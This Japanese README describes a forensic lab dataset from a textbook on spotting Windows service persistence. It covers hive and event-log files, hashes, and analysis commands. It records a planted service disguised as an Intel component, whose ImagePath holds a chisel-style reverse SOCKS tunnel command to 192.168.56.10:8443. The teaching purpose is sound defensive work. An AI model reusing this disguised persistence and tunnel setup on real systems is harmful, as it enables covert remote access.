# case_service — サービスという永続化（SCM データベース ＋ `7045` 導入イベント）

書籍『デジタル・フォレンジックの原理』第4部「レジストリ」第「サービスの構造を読む」章、および第7部「攻撃の痕跡」第「サービスという永続化を見抜く」章のハンズオン用に用意した、**Windows のサービスを悪性永続化として仕掛け、採取したデータ**です。検証用 VM（`WIN11JA114`、Windows 11 日本語）から採取したもので、実在の個人情報・資格情報は含まれていません。

仕掛けた検体は **chisel 風トンネルを模した良性のスタンドイン**（実体は無害）だが、レジストリとイベントログに残る痕跡は本物と同一である。binPath に埋め込んだ接続先 `192.168.56.10:8443` は**ルーティングされないホストオンリー・アドレス**で、外部へは一切到達しない。

このフォルダの肝は、**独立した二つの痕跡（SYSTEM ハイブのサービスキー ＝ System ログの `7045`）が同じ導入時刻を指す**ことを、保全データそのもので確かめられる点にある。

## 仕掛けたサービス

| 項目 | 値 |
|---|---|
| サービス名 | `IntelSvcHost`（正規ベンダ名を騙る擬装） |
| 表示名 | `Intel(R) System Host Service` |
| ImagePath | `C:\ProgramData\Intel\IntelSvcHost.exe client 192.168.56.10:8443 R:socks` |
| Type / Start | `own-process`（0x10） / `auto`（2） |
| ObjectName | `LocalSystem` |
| 導入時刻 | `2026-12-03T01:57:02.5838639`（キー LastWrite ＝ `7045` 一致） |
| 導入者 SID | `S-1-5-21-842971399-2517075446-1932419135-1001`（人間のユーザー） |

異常の指標が重なっている——**実体が `System32` の外（`ProgramData` 配下）／「System Host」を名乗るのに own-process で svchost 共有でない／binPath に接続先 IP が平文／正規ベンダ名の詐称**。

## ファイル

| ファイル | 内容 |
|---|---|
| `SYSTEM` | 保全した SYSTEM ハイブ（原名のまま）。`CurrentControlSet`（＝`ControlSet001`、`Select\Current`=1）に 655 サービス。`IntelSvcHost` キーの LastWrite は `2026-12-03T01:57:02.5838639` |
| `System.evtx` | System ログ（原名のまま）。2 件——`104`（ログクリア・`01:57:02.566`）と**サービス導入 `7045`**（`01:57:02.584`・binPath に C2 平文・`Security UserID`＝導入者 SID `…-1001`）。clean |
| `intelsvc.reg` | `IntelSvcHost` キーの `reg export`（UTF-16LE）。`ImagePath` が `hex(2)`（`REG_EXPAND_SZ`）で、デコードすると接続先が平文で現れる。ディスクイメージだけで定義を立証できる証拠 |

Security/System 系は `wevtutil epl`（エクスポート）で取り出しているため、ヘッダは正規化されており `flags=0x00(clean)` です。

## 完全性の検証

| 対象 | SHA-256 |
|---|---|
| `SYSTEM` | `7631eef86a7cd7c135e13562be77897c47029a880324953ed3667d38d19a2c4f` |
| `System.evtx` | `6c7194506eb3f76d967ff4ed13497f27704c3e5ca8f51985092a7b1c2a51697b` |
| `intelsvc.reg` | `ed664f1570efdd2721b697379125104aa80269b8a92c968603f022ed1f585599` |

```bash
shasum -a 256 SYSTEM System.evtx intelsvc.reg
```

## 読み方（クロスソースの突き合わせ）

**① 一覧に異物を拾う**（`dfir_service_list.sh`、第4部）。655 の正規サービスの中から、置き場・素性・引数・名前の異常で `IntelSvcHost` が浮かぶ。

```text
$ dfir_service_list.sh SYSTEM | grep -E 'service,start|IntelSvcHost'
service,start,type,account,svchost_group,image,servicedll,displayname,description
"IntelSvcHost","auto","own-process","LocalSystem","-","C:\ProgramData\Intel\IntelSvcHost.exe client 192.168.56.10:8443 R:socks","-","Intel(R) System Host Service","-"
```

**② いつ・誰が置いたか**（`dfir_service_added.sh`、第7部）。System ログの `7045` が導入時刻と導入者 SID を語る。

```text
$ evtx_decode -c System.evtx | dfir_service_added.sh | grep IntelSvcHost
2026-12-03T01:57:02.5838639Z,Intel(R) System Host Service,LocalSystem,S-1-5-21-842971399-2517075446-1932419135-1001,自動的な開始,C:\ProgramData\Intel\IntelSvcHost.exe client 192.168.56.10:8443 R:socks
```

**③ 鍵の LastWrite で裏を取る**（`regf_decode`、第4部）。レジストリとイベントログという別々の痕跡が、同じ瞬間を指す。

```text
$ regf_decode -p "/ROOT/ControlSet001/Services/IntelSvcHost" SYSTEM | head -1
/ROOT/ControlSet001/Services/IntelSvcHost|KEY|2026-12-03T01:57:02.5838639
```

サービスキーの LastWrite `01:57:02.5838639` と `7045` の導入時刻 `01:57:02.5838639` が**完全一致**する。片方だけなら偶然を疑えるが、独立した二つが揃えば導入の時刻は事実として確定する——「Fact is Fact」の積み上げである。`7045` が消されても SYSTEM ハイブのキー LastWrite が、逆に鍵が触られても `7045` が、時刻を語る。

## 採取方法

ラボの `WIN11JA114` に上記サービスを `sc create` で登録し（検体は良性スタンドイン）、SYSTEM ハイブと System ログを `reg save` / `wevtutil epl` で保全した。検証後はサービスを削除し実体も除去（`OpenService` が `1060` を返す状態まで復旧）している。保全済みのハイブとログには、導入の事実がそのまま残る——**ペイロードは消せても、永続化の設定とその登録記録は消えにくい**という、サービス調査の勘所を示すデータである。

ツールは本リポジトリの `src/` 以下にある——`dfir_service_list.sh` / `dfir_service_list.cmd` / `dfir_service_added.sh` は `src/dfir_tools/`、`regf_decode` / `evtx_decode` はそれぞれ `src/regf_decode/` / `src/evtx_decode/`。
